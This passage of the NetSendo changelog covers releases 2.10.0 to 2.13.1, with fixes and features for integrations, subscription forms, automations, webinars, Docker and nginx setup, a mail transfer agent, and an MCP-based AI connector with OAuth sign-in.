- **A form integration keeps the reason of a failed webhook.** An error answer that was not UTF-8 or was over 64 KB could not be saved as the integration's last error, and the failure counted twice towards the five after which the integration is switched off. The first 1000 characters are now kept.
- **An affiliate link works whatever page the visitor comes from.** The address of the previous page was cut by bytes too, so a long one with non-ASCII letters, or one that was not UTF-8, ended in a server error instead of the offer.
- **The Campaign Auditor shows the AI's growth recommendations.** With an AI integration connected, the advisor asks the AI for one or two growth ideas next to its rule-based advice, but the request failed on a missing relation before it was sent, so *Growth Opportunities* has never appeared on the audit page and only the log said why. They are now saved and shown, within the limit set in *Advisor Settings → Max Recommendations*.
  - The answer is read whether the AI sends a list, a single recommendation or a list inside an object, and has more room, so that longer languages are not cut off. A recommendation without a title or description is left out; an impact or a priority off the 1–10 scale, or an unknown effort level or category, is brought into the advisor's own scales.
  - An AI error or an unusable answer leaves the other recommendations and the audit as they are, and the log says what happened.
  - Covered by `tests/Feature/CampaignAdvisorGrowthRecommendationsTest.php`.
- **The AI model chosen in the advisor's settings is saved and used.** *Advisor Settings → AI Model* went back to the default after every save. The choice is now kept, and the whole audit uses it: the analysis of the subjects, the growth recommendations and the summary (only the summary was meant to). When the chosen model is switched off or deleted, the default one takes over.
- **Saving the advisor's settings on the audit page keeps the audit data period.** That form does not have the field, so every save there set the period chosen in the profile back to 30 days.
- **A quick win is listed once.** The advisor repeated the same advice for every message that needed it, and the copies used up the places meant for other recommendations.
- **An interrupted audit no longer blocks the next ones.** An audit stopped by a PHP error, or whose process was killed (a restart during an update, for example), stayed *in progress* for good, and every later audit of the account was refused. An error now ends the audit as failed, and an audit without an end after 15 minutes is closed as failed when the next one is started.
  - Covered by `tests/Feature/CampaignAuditorRunsAndSettingsTest.php`.
- **Calendly bookings reach NetSendo again.** With the default settings every booking failed on MySQL and MariaDB: the CRM history does not know the entry type the booking wrote, and the CRM task does not know its status. Nothing of the booking was saved, neither the contact nor the task. A booking now adds the contact, a *Meeting* entry in the contact's history and one open meeting task with the date and the meeting link. Cancellations failed the same way, and no-shows were ignored because NetSendo expected another event name than the one Calendly sends; both now close the task and appear in the history.
  - The task goes to the person chosen as the contact owner in *Settings → Calendly*, who was ignored for tasks. Without one, or when that user is not in the account, it goes to the contact's own owner, then to the user who connected Calendly.
  - The same booking sent again changes nothing: no second task, history entry or outgoing webhook, and a canceled meeting stays canceled. Autoresponders, notifications, automations and webhooks start only once the booking is saved; a failed attempt used to start them each time it was tried.
  - Every person at a group event has their own booking and task. The next person to book the same event used to replace the one before, so a cancellation by the first was lost. A meeting with hosts in two accounts is now kept in both.
  - The *Customer* status for new contacts, which the CRM does not have, made bookings fail too. It is now *Client*, also where it was already saved.
  - Covered by `tests/Feature/CalendlyBookingTest.php`.
- **A Calendly booking by a deleted contact is saved.** When the person, or only their CRM contact, had been deleted from NetSendo, the booking failed on every attempt and nothing of it was kept. The person now comes back with the booking and its task, as with a sign-up form or a shop order, and a deleted CRM contact returns with its status, owner and history.
  - Coming back does not bring back the mail from before: the person leaves the lists they were on, and planned messages and unfinished funnels do not resume. They join only the lists set for the booking in *Settings → Calendly*, and not those they had unsubscribed from, bounced on or never confirmed. An unsubscribed, bounced or inactive person stays so.
  - A booking takes the address off your blocklist, as signing up through a form does, also when the person had been deleted or their data erased. They join the lists set for the booking and can be written to again. A booking made before the address was blocked, such as an old webhook run again, does not lift the block and adds the person to no list.
- **A deleted contact can be added to the CRM.** Adding a CRM contact with the email of a person deleted from the contacts ended in a server error. The person now comes back with the details from the form, together with their earlier CRM contact if they had one. The mail from before does not come back: they are on none of the lists they were active on, and planned messages and unfinished funnels do not resume. An unsubscribed, bounced, inactive or blocked person stays so.
- **A shop order by a deleted contact does not bring back their old mail.** A WooCommerce or Shopify order put a deleted buyer back on every list they had been active on, and the messages and funnels from before the deletion went on. They now join only the list of the order, and its sequence starts from the beginning, as for a new buyer.
  - Covered by `tests/Feature/DeletedPersonReturnTest.php`.
- **A WooCommerce shop is shown as connected only when its products can be read.** The connection test asked the shop for the index of its REST API, which WooCommerce gives to anyone, so it passed and the shop was shown as connected with a key the shop did not accept. The product picker of the template builder then answered with a server error and the shop's own sentence ("Sorry, you cannot list resources"). The test now asks for the list of products, as the picker does, and says what is wrong: the shop cannot be reached or does not answer in time; the shop does not recognise the key; the key is rejected (wrong secret, no read permission); the key belongs to a user who may not read products; a firewall or password protection stands in front of the REST API; or no WooCommerce REST API answers at the address. A shop with no products passes.
  - The product endpoints of the template builder (`GET /api/templates/products/woocommerce`, its categories, a single product and its variations) answer a refusal with HTTP 422 and that message, a shop that is down with 502 and one that is slow with 504, instead of 500. The answer has a `reason` code and never the raw answer of the shop, the address of the request or the keys.
  - A shop saved with `www.` whose server redirects to the bare domain, or the other way round, can be read: the key is kept on a redirect within the same shop. A redirect to any other address, or from `https` to `http`, is not followed, and the message names the address.
  - *Test connection* on a saved shop now sets its status: a passed test marks it connected, a refused key or a wrong address marks it not connected, and a shop that is down for a moment keeps the status it had. A changed address, key or secret is tried as soon as it is saved, and a refusal is shown with its reason. Shops connected before this version keep their status until *Test connection* is run; the product picker shows the reason in the meantime.
  - After the address or the key of a shop is changed, product lists read from the previous address are no longer shown.
  - Covered by `tests/Feature/WooCommerceProductAccessTest.php`.

## [2.13.1] – Choice fields and consent in subscription forms - 2026-12-04

**Release date:** 2026-12-04

### Fixed

- **Subscription forms show select, radio and checkbox fields as such** ([#143](https://github.com/NetSendo/NetSendo/issues/143)). Every custom field was rendered as a text box. A select field is now a drop-down list, a radio field a set of radio buttons and a checkbox field with options a set of checkboxes, each with the field's own options; a checkbox field without options is a single box for a consent, never ticked in advance, with its label as the consent text. The form takes the field's current type and options, so forms saved before a field was changed show it correctly too. The form builder preview shows the same controls.
- **Answers to choice fields are checked and stored.** A required consent or a required checkbox group must be ticked (a posted `0` does not count); an answer that is not one of the field's options is refused, and select and radio fields take one answer only. A ticked consent is stored as `1`, several ticked options as `Option A, Option C`.
- **A form writes only the custom fields of its own account.** The submitted field numbers came from the visitor's browser and were not checked, so a crafted submission could store a value under another account's field. Such fields are now ignored, and the form builder lists only the account's own custom fields (it listed the public fields of every account).
- **The JavaScript embed shows the form.** The embed script put the form's HTML into a JavaScript string without escaping its line breaks, so browsers rejected the whole script and the form never appeared.

## [2.13.0] – Brain conversations for agents, Brain answers the current question - 2026-11-30

**Release date:** 2026-11-30

### Added

- **Brain conversations can be deleted.** The conversation list in *NetSendo Brain → AI Chat* has a delete button next to the rename button (shown on hover on a computer, always on a phone), with a confirmation. The conversation and its messages are deleted; plans and goals started in it are kept and only lose the link to it. Deleting the open conversation returns the chat to an empty one. Also in the API: `DELETE /api/v1/brain/conversations/{id}` (`brain:write`).
- **Agents can hold conversations with Brain over the API and MCP.** New endpoints `POST /api/v1/brain/conversations` (start one, optional `title`) and `PUT /api/v1/brain/conversations/{id}` (rename), both `brain:write`; `GET /api/v1/brain/conversations` takes `channel` and `search` filters. Seven new MCP tools: `list_brain_conversations`, `get_brain_conversation`, `create_brain_conversation`, `send_brain_message`, `update_brain_conversation`, `delete_brain_conversation` and `decide_brain_plan` (approve or reject a plan Brain proposed; its description tells the agent to act only on the user's decision). The MCP client now has 147 tools. The AI connector (`/mcp`) offers the `brain:read` and `brain:write` permissions on its consent screen, so apps connected through it can use these tools once the user grants them.

### Changed

- **Brain chat over the API runs in its own `api` channel.** `POST /api/v1/brain/chat` without `conversation_id` used to continue the panel's active web conversation; it now continues the latest agent conversation (active in the last two hours) or starts a new one, and those conversations are marked `api` in the conversation list. A `conversation_id` that does not exist or belongs to another user now answers 404 instead of silently starting a new conversation. The panel chat is unchanged.

### Fixed

- **Brain answers the question you just asked.** The conversation history sent to the AI was in reverse order, so its last message was always the first question of the conversation: every reply in a conversation answered that first question again, in the panel, over the API and in Telegram. Long conversations also sent the oldest 20 messages instead of the newest. The check that treats a short "yes" or "do it" as a reply to Brain's last question read Brain's first reply for the same reason.
- **The Brain conversation list previews the last message**, not the first one: the newest-first ordering of the preview was added after the relation's own oldest-first ordering, so every conversation showed its opening message.
- **Deleting a message keeps the list's tab and filters** ([#132](https://github.com/NetSendo/NetSendo/issues/132)). After deleting from a filtered tab such as *Drafts*, the list showed every message while the tab stayed selected; it now returns to the same filtered list.
- **A pixel script address that is not a number answers 404**, not a server error: `/t/pixel/abc` (often requested by scanners) failed with a type error.

## [2.12.4] – Dependency updates, AI connector kept working - 2026-11-23

**Release date:** 2026-11-23

### Changed

- PHP dependencies updated within their minor versions: Laravel 13.43, laravel/mcp 1.2.1, Reverb 1.14, Sanctum 4.5, Tinker 3.2, spatie/laravel-backup 10.5, Ziggy 2.7, Scramble 0.13.55, and the development tools Pail, Pint, Sail and Collision.

### Fixed

- **The AI connector (`/mcp`) kept working with laravel/mcp 1.2.1.** The new version reads a tool's input schema as an array when the tool is called, so without this change every tool call through the connector failed with an internal error. The list of tools that clients see is unchanged.

## [2.12.3] – A broadcast mailbox for lists sending from Gmail - 2026-11-22

**Release date:** 2026-11-22

### Added

- **A list can name a broadcast mailbox for its campaigns.** Gmail mailboxes never send campaigns (Google limits a personal account and NetSendo cannot handle its bounces), yet a Gmail mailbox is a sensible default for a list's autoresponders, system emails and individual emails. Since 2.12.2 a campaign to such a list was refused, which left the list with no way to send a campaign at all. A list now has a second mailbox, *Broadcast mailbox (campaigns)* in *List → Settings → Sending* (shown when the default mailbox cannot send campaigns) and `broadcast_mailbox_id` in the API and MCP (`update_contact_list`). A campaign whose mailbox — its own or its list's default — cannot send campaigns goes out from the broadcast mailbox of its first list that has one; autoresponders, system emails and `send_email` keep using the default mailbox. The broadcast mailbox must belong to the account and allow *One-time (Broadcast)* messages, so a Gmail mailbox cannot be chosen.
- The campaign editor shows which mailbox the campaign goes out from, or why it cannot be sent, with a link to the list settings. `send_campaign` and `schedule_campaign` return the actual sender in `sender`.

### Changed

- A campaign that inherits a Gmail mailbox from its list, with no broadcast mailbox on the list, is refused like one whose own mailbox is Gmail, instead of going out from the first mailbox allowed to send broadcasts. The `422 Mailbox Not Allowed` response lists the campaign's lists and points to `broadcast_mailbox_id`. A campaign with no mailbox named anywhere, a full mailbox and autoresponders still fall back as before.

### Fixed

- A campaign whose mailbox was the account default showed *Automatic* in the mailbox field, though the campaign kept that mailbox.

## [2.12.2] – Campaigns keep their sender too - 2026-11-22

**Release date:** 2026-11-22

### Fixed

- **A campaign whose mailbox cannot send campaigns went out from another address.** 2.12.1 stopped this for `POST /api/v1/email/send` and `/email/batch`, but a campaign (`broadcast`) with a Gmail mailbox, or a mailbox with *One-time (Broadcast)* switched off, still went out from the first mailbox allowed to send broadcasts, whether it was sent with `send_campaign`, `schedule_campaign` or from the panel. On one account three campaigns to a one-person list went from a shop's address. Such a campaign is now refused before it is queued: the API answers `422 Mailbox Not Allowed` with the mailbox and a pointer to `send_email` (one person) and `send_campaign_test` (preview), and the panel shows the error on the mailbox field when the campaign is sent or scheduled (a draft may keep the mailbox). If the mailbox loses the type after queueing, the send job fails the entry with the reason instead of rerouting it. A campaign without its own mailbox (taken from its list or the account default), a full mailbox and autoresponders still fall back as before.

## [2.12.1] – Imports stay quiet, emails keep their sender - 2026-11-22

**Release date:** 2026-11-22

### Added

- **Settings → Defaults → Subscription: "Notify me about new subscribers".** One switch turns off the "New subscriber on list" email for every list of the account (`settings.subscription.notify_admin`, also through `PUT /api/v1/settings/list-defaults`). It is on by default, so nothing changes until it is switched off. A single list can still be silenced in *Settings → System emails*.

### Fixed

- **A CSV import sent the list owner one "New subscriber on list" email per imported contact.** A migration of about 15 000 contacts sent as many emails through the account's SMTP, used up its sending limit and got a freshly warmed-up domain greylisted at Gmail. Imports (panel and `POST /api/v1/lists/{id}/import`), bulk add / copy / move, list transfers when a list is deleted, the members endpoints of the API and `POST /api/v1/subscribers/batch` no longer notify the admin. Autoresponders, automations and webhooks still run as the import options say.
- **An empty "Notification email" field looked like "off" but sent to the account's email.** The field now says so, and says where the notification is switched off.
- **An email sent with `POST /api/v1/email/send` (MCP `send_email`) could go out from another mailbox than the one named.** Gmail mailboxes cannot send broadcasts, the endpoint stored every email as a broadcast, and the send job then swapped the mailbox for the first one allowed to send broadcasts, while the API had answered "queued" with the Gmail mailbox's name. On one account six personal emails went out from a shop's address in two weeks. Such an email is now an individual one (`messages.is_individual`, added by the automatic migration): a mailbox that allows broadcasts or autoresponders sends it, Gmail included, and it goes from that mailbox or not at all. A named mailbox that cannot send it gets `422` with its `allowed_types`; one switched off, left without those types or over its daily limit by the time of sending fails the entry with the reason. `POST /api/v1/email/batch` refuses a named mailbox without broadcasts (`422`) instead of swapping it. Both endpoints now return the sender as `mailbox_id` and `from_email`.

## [2.12.0] – Automations that run, saved segments - 2026-11-16

**Release date:** 2026-11-16

### Added

- **Saved segments (Contacts → Segments).** A segment is a named set of conditions that keeps itself up to date, instead of a list filled by hand ("opened, did not click"). Conditions: on a list / not on a list, has a tag / does not, a custom field (the same comparisons as the message audience filters), opened / clicked in the last N days or not for N days, opened / clicked a given message or not, added in the last N days or more than N days ago; all of them or any of them. The builder counts the people as you edit and shows a few example addresses. Available on SILVER.
  - **A message can target a segment** (*Audience* tab, or `segment_id` in the API): it then goes only to the people on its lists who are in the segment, counted at the moment of sending. Autoresponders check the segment for each new subscriber. Deleting a segment sends its messages to their whole lists again.
  - `GET /api/v1/segments` and `GET /api/v1/segments/{id}` (with a fresh count). New tables/columns `segments` and `messages.segment_id`, added by the automatic migration.
- **CRM → Tasks: "Close stale automatic tasks".** Tasks that follow-up sequences created and that are more than 14 days overdue can be closed in one click; their sequences stop. Tasks added by hand and tasks synced to a calendar stay.

### Changed

- **The dashboard puts clicks before opens.** Apple Mail and Gmail open messages without a reader, so the open rate is marked as overstated.
- **The automation builder offers only triggers that run.** "List join" and "Subscriber activated" were never raised; they meant the same as "Signup to list" (which fires after double opt-in confirmation), and existing rules with them become signup rules. Trigger names follow the interface language.
- **The default "After the meeting" CRM sequence runs after completed meetings only**, not after any task; existing default copies are changed by the migration unless they have conditions of their own. A task a sequence created no longer enrolls the contact in another sequence, and contacts of a CRM file import are not enrolled in "on contact created" sequences.

### Fixed

- **Subscribers' opens and clicks were never recorded on the subscriber.** Tracking stored each open and click but left `opens_count`, `clicks_count`, `last_opened_at` and `last_clicked_at` untouched, so the subscriber card, list engagement ("most engaged", "never engaged", seen as 711 of 711 on a list with 233 openers), exports and engaged/not engaged filters read 0 for everyone. Tracking now writes them (counts are unique per message), and the migration rebuilds them from the stored opens and clicks.
- **"No activity" automations never ran**, including the default "Cold Lead Detection" rule active on every installation, and so did messages triggered by inactivity: nothing raised `subscriber_inactive`. An hourly job (`automations:process-inactivity`) now runs such rules for subscribers who have neither opened nor clicked for the rule's days (default 30; counted from joining the rule's list when it has one), once per subscriber until they open or click again, up to 1000 subscribers per rule per run. **After updating, "Cold Lead Detection" starts tagging quiet subscribers** (`add_tag` + `add_score`, no emails); switch it off in *Automations* if that is not wanted.
- **"Field changed", "Click on a specific link" and "Pixel: return visit" automations never ran.** Field rules now run when a field of an existing subscriber changes (a standard field or a custom field, optionally to a given value; not for fields set while a subscriber is created, and not for a rule's own *update field* action). Link rules run on a click whose address matches the rule's link and need one. Return-visit rules run when an identified visitor comes back after at least a day (or the rule's `min_days_away`).
- **URL patterns with `*` never matched** in automation triggers ("page visited", link rules): `https://shop.example.com/offer*` was turned into a pattern that only matched dots.
- **A list filter on "email opened", "link clicked" or "email bounced" rules never matched.** The events read the message's list from a column removed in December 2025 (a message has several lists now); they now carry all of the message's lists.
- **"CRM contact created" automations ran twice** for contacts converted from a subscriber by an automation.
- **Automation builder: the list filter of a new rule showed an empty box** instead of "All lists", and the URL pattern field of "page visited" rules was in Polish only. Triggers without an icon of their own (unsubscribed, bounced, the pixel triggers) now have one.
- **AI apps could not sign in on installations whose nginx file denies hidden paths.** Some installations carry a `docker/nginx/default.conf` with `location ~ /\. { deny all; }`. That rule also blocked `/.well-known/oauth-…`, where AI apps look up how to sign in, so they got `403` and gave up. The same copies served scripts and styles uncompressed. `docker compose pull` never replaces that file, so updates did not help. The current file now refuses hidden files itself (`.git`, `.env`, `.htaccess`) except `/.well-known/`, and keeps PHP requests open for up to 300 seconds like those copies did. The README (*Troubleshooting*) and `docs/MCP_CONNECTOR.md` say how to check a copy and replace it.

## [2.11.4] – The webserver reports healthy - 2026-11-13

**Release date:** 2026-11-13

### Fixed

- **The webserver container was always "unhealthy", though the site worked.** Its healthcheck asked `http://localhost/`, which in the nginx image resolves to `::1` first, and nginx listens on IPv4 only, so every check was refused. Monitoring that reads Docker's health saw a broken webserver on every installation, and the opt-in `mcp` service, which waits for a healthy webserver, could not start. The check now asks `http://127.0.0.1/`. Nothing in the app changed, only `docker-compose.yml`, so pulling the new image alone does not fix it: take the new file as described in README → Updates, or change `localhost` to `127.0.0.1` in the webserver's `healthcheck`, then `docker compose up -d`.

## [2.11.3] – Birthday, anniversary and date automations run; stuck CRM follow-ups stop - 2026-11-12

**Release date:** 2026-11-12

### Fixed

- **Birthday, subscription-anniversary and "date reached" automations never ran.** The job that checks them every minute asked for a `contactList` relation the subscriber does not have and logged "DateTriggerService error: Call to undefined method App\Models\Subscriber::contactList()" each time (seen about 60 times an hour on a client installation). Behind that error the queries would have failed or misfired too: they read a `birth_date` column and a custom-field `slug` that do not exist, and the birthday condition was joined with `OR`, so it was not limited to the account. Now:
  - **The birthday comes from a custom field** of type *date* whose name or label mentions it (`urodzin…`, `birth…`), stored as `YYYY-MM-DD` or `DD.MM.YYYY`. Subscribers have no built-in birthday field; without such a custom field birthday automations have no one to run for. The age is taken from that field.
  - Only deliverable subscribers of the account who are an active member of at least one of its lists count.
  - **Rules limited to a list now match.** The date events did not say which lists the subscriber is on, so a rule with a list — which is what a message sent "on the subscriber's birthday" or "on the anniversary" creates — never matched. The events now carry the subscriber's active lists.
  - **A "date reached" rule runs on its own date only, once per subscriber.** The job ran every "date reached" rule of the account whenever any of them was due, so a rule set for another day ran too, and two rules on the same day ran each other twice.
- **A CRM follow-up sequence of a deleted contact failed every five minutes forever** ("Follow-up processing error … Attempt to read property "id" on null", and `crm:process-follow-ups` reported a failure on every run). CRM contacts are soft-deleted, so their enrollments stayed active. Such an enrollment is now cancelled, as is one whose sequence is gone, and cancelling no longer collides with an earlier cancelled enrollment of the same contact and sequence.

## [2.11.2] – Webinar room chat that works, webinar times in the right timezone - 2026-11-12

**Release date:** 2026-11-12

### Fixed

- **The chat of the webinar room said "Loading chat…" forever.** The room (`/webinar/{slug}/watch/{token}`) had a chat panel but no code behind it and no public endpoint, so neither the chat script of an auto-webinar nor anything else ever appeared. The room now polls `GET /webinar/{slug}/chat/{token}` every 4 seconds and posts through `POST` on the same address (rate-limited per registration).
  - **Auto and hybrid webinars** replay their chat script on each viewer's own session clock: a line set at 00:25 appears 25 seconds after that viewer's session started, a late joiner sees what was "said" before they arrived, and lines not yet due never reach the browser. "Show randomly" lines are chosen once per viewer, so they do not flicker between polls. On a recording a viewer sees their own messages and what the host wrote; in a live session everyone sees the session's chat.
  - Viewers can write. The Studio's chat mode applies: *host only* refuses messages, *Q&A only* saves them as questions, *moderated* (or "require approval") keeps a message hidden from others until the host approves it, and slow mode makes a viewer wait. A message waiting for approval is no longer broadcast to other viewers before it is hidden.
  - A recording shows the Studio's viewer count (base ± variance) instead of "0 viewers".
- **Turning "Chat enabled" off in the Studio did not remove the chat from the room**, and the Studio showed the raw key `webinars.chat.disabled`. The room now leaves the panel out (and an open room drops it at the next poll), and the Studio texts exist in all four languages.
- **Leaving the webinar room answered HTTP 500.** Carbon 3 returns signed differences, so the watch time added on leaving was negative and MySQL refused it for the unsigned column. The watch time is now counted forward from joining. The "session ended" check of the room had the same sign error.
- **A slot picked on the sign-up page of an auto-webinar started an hour late in Europe/Warsaw** (the zone's offset late in general; UTC was unaffected). The page lists slots in the schedule's timezone, but the chosen value was read as UTC. The slots now carry their offset (`2026-11-12T18:40:00+01:00`), a value without one is read in the schedule's timezone, and sessions are stored in UTC. The same applied to registrations without a picked slot (*on demand*) and to sessions created from the schedule. A schedule without its own timezone now generates slots in the webinar's timezone, the one its page names. Sessions booked before this fix keep their stored time.
- **Time differences were counted backwards in several places since the move to Carbon 3**, which returns signed differences (`$later->diffInDays($earlier)` is negative) where Carbon 2 always returned a positive number:
  - **The automation condition "subscribed at least N days ago" (`subscribed_days_ago`) never matched**, so rules with it never ran. It now counts whole days since the subscriber joined the event's list.
  - **Brain's CRON gave the lowest urgency to the agents that had been idle the longest** (down to negative scores: an agent last run 14 days ago scored −16 instead of 25), so their tasks lost to those of agents that had just run. Urgency now grows with the days since the agent's last successful run, as intended.
  - **"Avg. duration" in *Settings → CRON* was negative.**
  - **CRM task reminders reached Google Calendar as "0 minutes before"** instead of the time between the reminder and the task. A task with a reminder but no due date could not be synced at all; it now gets the calendar's default reminders.
  - **Copying the chat of an ended live session into an auto-webinar's chat script failed on MySQL** (`POST /webinars/{webinar}/auto-config/import-chat`, and the chat step of `…/auto-config/convert`): every message got a negative show time, which the column refuses. Messages now keep their offset from the session's start; one written before the start shows at 0:00.
- **A live or hybrid webinar set for 19:00 started at 19:00 UTC, not 19:00 in its timezone.** The panel sends the start time without a timezone, and it was read as UTC: in Europe/Warsaw the countdown, the watch page, the reminders and the calendar file said 20:00 (in winter; 21:00 in summer), while the sign-up page, the confirmation email and the 24-hour reminder printed the stored digits and said 19:00. The time typed when creating or editing a webinar is now read in the webinar's timezone (its own, or the owner's account timezone, also when the timezone is changed in the same save) and stored in UTC; a value sent with an offset (`2026-11-20T18:00:00Z`) keeps it. The edit form shows the time in that zone and says which zone it is, and creating a webinar refuses a time that has already passed there. Every place that shows the time converts it: the sign-up page, the screen after signing up, the watch page, the confirmation and reminder emails, the page builder's date blocks and the `{{webinar_date}}`/`{{webinar_time}}` tokens. A registrant who picked no timezone sees the webinar's instead of UTC.
  - **Hosts: re-check upcoming live and hybrid webinars.** Webinars scheduled before this version keep their stored instant, which is the one the countdown and the reminders already used: one entered as 19:00 in Warsaw now shows as 20:00 everywhere, the sign-up page and the emails included. If 19:00 was meant, open the webinar, set 19:00 again and save.
- **Watch time in the webinar room counted time nobody watched**, which put people on the webinar's "attended" list (and gave the attended tag's follow-ups) who had not watched the minimum. Coming back to the room added the whole time since the first visit, the time away included; waiting in the countdown counted as watching; and the room's own reload at the start could close the new visit, so what was watched after it was lost and the viewer counted as gone. Watch time is now counted per visit and from the session start, and a page that reports leaving late closes only its own visit (new column `webinar_registrations.visit_started_at`; added by the automatic migration).
- **Public webinar pages declared Polish whatever their language** (`<html lang="pl">`), and the thank-you screen wrote the time as "12.11.2026 o 21:25" in every language. The pages now declare the page's language, the time reads "12.11.2026 · 21:25", and the room's "your browser cannot play this video" text is translated.

## [2.11.1] – No 502 after an update: the webserver restarts with the app - 2026-11-12

**Release date:** 2026-11-12

### Fixed

- **Pages answered 502 after an update until the webserver was restarted by hand.** nginx looks the app's address up once, when it starts (`fastcgi_pass app:9000`). `docker compose up -d` with a new image recreates the app container, which often gets a new address on the Docker network, and nginx kept sending every request to the old one ("connect() failed (111) while connecting to upstream"). On 2026-11-12 this hit 7 of 16 hosted installations after the update to 2.11.0. `docker-compose.yml` now has `restart: true` in the webserver's dependency on the app, so Docker Compose (2.17 or newer) restarts the webserver whenever it recreates the app. Installations that keep their compose file: after an update run `docker compose restart webserver` (README → Updates). podman-compose accepts the setting but does not act on it.

## [2.11.0] – NetSendo MTA in every installation, with what the server needs to send - 2026-11-12

**Release date:** 2026-11-12

### Changed

- **NetSendo MTA starts with every installation and works for GOLD.** The MTA container (`nmi-mta`) used to start only with `docker compose --profile nmi`, was built on the server from files `install.sh` never downloads, and the provider was hidden unless `NMI_ENABLED=true`, which no installation had. Now the MTA is part of `docker-compose.yml` like the other services, from a published image (`ghcr.io/netsendo/netsendo:mta-<version>`, built by the same workflow as the app), and the **NetSendo MTA** provider is offered in *Settings → Mailboxes* wherever it answers. Without GOLD the provider shows its GOLD badge; the MTA relays nothing until a GOLD installation saves a mailbox with this provider, because it only accepts sessions that log in with a login NetSendo issued.
  - **`NMI_DISABLED=true`** in `.env` hides the provider and stops NMI's scheduled jobs. **`NMI_ENABLED` is no longer read**: `.env` files made from the example before this version say `NMI_ENABLED=false` without anyone having chosen it.
  - The MTA publishes no port on the server (several installations on one host no longer collide on 2525/2587), and its configuration and plugins are in the image, so nothing is mounted from the installation's folder. The app reaches it by the service name, `nmi-mta` (`NMI_MTA_HOST`; `netsendo-mta` keeps working while the container has that name).
- **The SPF record of a domain that sends through NetSendo MTA must name the address the mail leaves from.** Deliverability used to ask for `include:_spf.<installation's host>`, a record nobody publishes. It now checks for the server's public address (or the mailbox's dedicated IP) as `ip4:`/`ip6:`, with ranges, warns when it is missing, and the generated record adds it.

### Added

- **"Can this server send mail"** in the NetSendo MTA part of the mailbox form and on *Settings → Mail Infrastructure*. The MTA checks it by itself, at start and every few hours, the way a receiver sees it: it greets a Gmail MX on port 25 (sending nothing) and reads the address the MX names. The box shows:
  - **outbound port 25**: open, or blocked by the server's provider (then mail would stay in the queue), with what to do;
  - **the server's public address and its PTR record**, and whether the PTR name resolves back to the address;
  - **the SPF entry** (`ip4:…`) to add to the sending domain's record, with a copy button.
- **The MTA introduces itself by the server's PTR name.** Mail without a dedicated IP used the container's host name in HELO, which no receiver can resolve. When the PTR of the server's public address names a host that resolves back to it, the MTA now uses that name; `NMI_HELO_HOST` still overrides it. `NMI_EGRESS_PROBE=false` turns the check off.
- **Step-by-step guide: port 25, PTR and SPF** (`docs/NMI.md`, linked from the panel): what each provider (Google Cloud, AWS, Azure, DigitalOcean, Hetzner, Vultr, Linode, OVHcloud, Contabo) does with port 25, where to set the PTR at each of them, and how to add the address to an existing SPF record.

### Upgrading

- Take the new `docker-compose.yml` (it adds the `nmi-mta` service and the `nmi-*` volumes) and run `docker compose pull && docker compose up -d`. An installation that keeps its old compose file goes on working; the mailbox form then says the MTA does not answer.
- Installations that ran the MTA with `--profile nmi` and `--build`: the new service uses the published image, so drop `--profile nmi` and `--build`. Remove `NMI_ENABLED` from `.env`.
- Covered by `tests/Feature/NmiDefaultOnTest.php` and `docker/haraka/test/egress.test.js` (`node --test`).

## [2.10.0] – AI connector: connect Claude and other AI apps by sign-in, faster first load - 2026-11-11

**Release date:** 2026-11-11

### Added

- **AI connector: connect Claude, Hermes and other AI apps by address and sign-in.** Every installation now serves a remote MCP endpoint at `https://<your-domain>/mcp`. You paste that address into the AI app, the app sends you to NetSendo, you sign in and choose what it may do, and it works with your account through the same 140 tools as the npm MCP client. No API key to create or paste, and no Node.js on your computer.
  - **Settings → AI connector** shows the address of your installation, the apps that are connected (with *Disconnect*, which takes effect on the next request) and step-by-step instructions for Claude, Claude Code, Hermes Agent, ChatGPT, Cursor, VS Code, Gemini CLI and hosts that only run local commands, in Polish, English, German and Spanish.
  - **The sign-in screen** names the app, says whether its identity is confirmed (Claude's published identity is), self-declared, or published on one site while returning to another (a warning), shows which NetSendo account is signed in, and lists the requested permissions with checkboxes, so you can grant fewer. The permissions are the same ones API keys have (`lists:read`, `subscribers:write`, `messages:write`, …).
  - **A connected app acts as the user who approved it.** It sees that user's data only: an app connected by a team member does not get the account owner's access. The account owner sees and can disconnect the apps of team members.
  - **Sign-in follows what MCP hosts expect**: OAuth authorization code with PKCE, Client ID Metadata Documents and dynamic client registration, refresh tokens that are replaced on every use, token revocation, and the discovery documents under `/.well-known/`. Access tokens live one hour; an app that is not used for 90 days has to sign in again. Only hashes of tokens are stored.
  - **One app cannot occupy the installation**: an app may send 120 requests a minute and run two tool calls at the same time, all apps together three; a call over the limit answers "busy, call again", which the assistant does by itself. The limits can be changed in `.env`.
  - **A host that cannot sign in** can call `/mcp` with a NetSendo API key in the `Authorization: Bearer` header.
  - **For self-hosting:** cloud apps such as Claude connect from their provider's servers, so the installation needs a public HTTPS address; the bundled nginx configuration needs no change and there is no new container. `MCP_CONNECTOR_ENABLED=false` in `.env` turns the connector off. Requirements, reverse proxy notes, settings and troubleshooting: `docs/MCP_CONNECTOR.md`.
  - API keys, the REST API and the local MCP client (`@netsendo/mcp-client`) work as before.

### Changed

- **The application image contains the MCP tools** (`/opt/netsendo-mcp`, built from `mcp/`): the connector runs them with the Node.js that is already in the image. Custom image builds need the new step in `docker/php/Dockerfile`.
- The built files of the MCP client kept in the repository (`mcp/dist`) are rebuilt from the current source, which they had fallen behind: `send_sms` passes the SMS text under the name the API expects (fixed in the source in 2.7.2). The connector uses this build. The npm package `@netsendo/mcp-client` 1.6.0 was published before that fix and is not changed by this release.
- The migration adds the tables `connector_clients`, `connector_connections`, `connector_tokens` and `connector_auth_codes`. A daily task (`connector:prune`) removes expired sign-in codes, tokens and connections.
- **`docker/nginx/default.conf`:** compression is on for pages, API answers and text assets, also for requests that arrive through a proxy speaking HTTP/1.0, and files under `/build/assets/` (their names carry a hash) are cached for a year as immutable. The file is mounted from the installation's folder, so an existing installation gets this by taking the new file and restarting the `webserver` container.
- After a language switch the page's `lang` attribute follows the new language.

### Performance

- **The first load is about a quarter of what it was.** Every page, the sign-in page included, downloaded all four interface languages inside the start-up script (1.85 MB). Now only the language in use is downloaded, as a file of its own that the browser fetches together with the script: 0.42 MB of script and about 0.36 MB of texts. English, the fallback for a missing text, is fetched only when a text really is missing; switching the language downloads the new one first.
- **Guests no longer download the whole panel in the background.** After every full page load the browser fetched the scripts of all pages (286 files, 7.7 MB) so that later navigation is instant. That now happens only for a signed-in user. On the sign-in page a visit went from about 250 requests and 9 MB to 15 requests and 1.2 MB.
- **Built scripts and styles are compressed in the image.** Each has a ready `.gz` file next to it, which the bundled nginx serves as is. Until now they travelled uncompressed unless a proxy in front compressed them, and nginx's default compresses HTML only.

### Upgrading

